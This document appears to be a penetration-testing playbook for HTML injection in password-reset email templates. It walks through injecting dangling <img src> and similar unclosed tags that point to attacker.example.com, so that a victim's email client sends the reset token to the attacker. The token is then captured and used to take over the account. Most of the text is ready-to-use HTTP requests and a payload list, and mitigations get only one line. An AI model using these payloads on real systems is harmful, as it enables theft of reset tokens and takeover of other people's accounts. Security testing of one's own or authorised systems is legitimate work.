# Email HTML Injection — Token Exfiltration via HTTP Leak (Dangling Markup)

## Overview

User-controlled input in email body template unsanitized → attacker injects dangling `<img src>` → email client exfiltrates reset token. Unauthenticated. No victim click required (some clients auto-load images).

---

## Indicators of Vulnerability

- Endpoint accepts param controlling email body (`emailBody`, `body`, `template`, `message`, `html_body`, `email_template`, `content`)
- User value reflected in HTML email without sanitization
- Template uses placeholder like `[RESET-LINK]` appended after user-controlled text
- Basic HTML injection (`<b>test</b>`) renders in received email

---

## Variant 1: Dangling `<img>` Tag to Consume Reset Token

### Mechanics

App inserts user-controlled content before reset link placeholder. Unclosed `src` attribute causes email client to treat everything up to next quote/angle bracket as URL — including reset token.

### Step 1: Identify user-controllable email template parameters

```http
POST /forgot-password HTTP/1.1
Host: target.example.com
Content-Type: application/x-www-form-urlencoded

email=victim@example.com&emailBody=Default+template+text+[RESET-LINK]
```

### Step 2: Test HTML injection

```http
POST /forgot-password HTTP/1.1
Host: target.example.com
Content-Type: application/x-www-form-urlencoded

email=attacker@example.com&emailBody=<a href="http://attacker.example.com">click</a>+[RESET-LINK]
```

If link renders as HTML → injection confirmed.

### Step 3: Inject HTTP Leak payload

```http
POST /forgot-password HTTP/1.1
Host: target.example.com
Content-Type: application/x-www-form-urlencoded

email=victim@example.com&emailBody=<img src="http://attacker.example.com/?id=
```

Rendered email:
```html
<img src="http://attacker.example.com/?id=https://target.example.com/reset?token=SECRET_TOKEN">
```

### Step 4: Capture token

```
GET /?id=https://target.example.com/reset?token=abc123def456 HTTP/1.1
Host: attacker.example.com
```

### Step 5: Use token

```
https://target.example.com/reset?token=abc123def456
```

---

## Variant 2: Alternative HTTP Leak Elements

```html
<script src="http://attacker.example.com/?id=
<link rel="stylesheet" href="http://attacker.example.com/?id=
<iframe src="http://attacker.example.com/?id=
<div style="background-image: url('http://attacker.example.com/?id=
<style>@import url('http://attacker.example.com/?id=</style>
```

Reference: [cure53/HTTPLeaks](https://github.com/cure53/HTTPLeaks)

---

## Reconnaissance

```bash
# Common parameter names in forgot-password / notification endpoints:
# emailBody, body, template, message, html_body, email_template, content

# Step 1: ID parameter — intercept POST, inspect all params
# Step 2: Probe — inject <b>test</b>; bold in email = HTML injection present
# Step 3: Confirm HTTP leak — inject <img src="http://UNIQUE-ID.oast.pro/?x=
#         Check oast.pro for incoming interaction

# Tools:
# - http://UNIQUE-ID.oast.pro/ (OOB interaction — no setup required)
# - OmniOAST Caido plugin
# - python3 -m http.server 80 (needs public IP/VPS)
```

---

## Validation

1. Confirm HTML injection renders (screenshot or email source)
2. Set up listener on attacker host
3. Trigger reset for test account (own both sender and recipient)
4. Show server log with reset token as `id` param value
5. Use token to reset password — demonstrating full ATO

---

## Key Takeaways

- Vuln in app's email template handling, not email provider
- Unauthenticated attack surface — any visitor can trigger reset for any email
- Victim opens email only (no link click); some clients pre-load images automatically
- Distinct from Referer-based token leaks — no redirect needed
- Dangling markup applies broadly: any context where attacker text precedes secret in HTML attribute
- Mitigations: sanitize/reject HTML in email body params; server-side templates never exposing token in user-controllable position
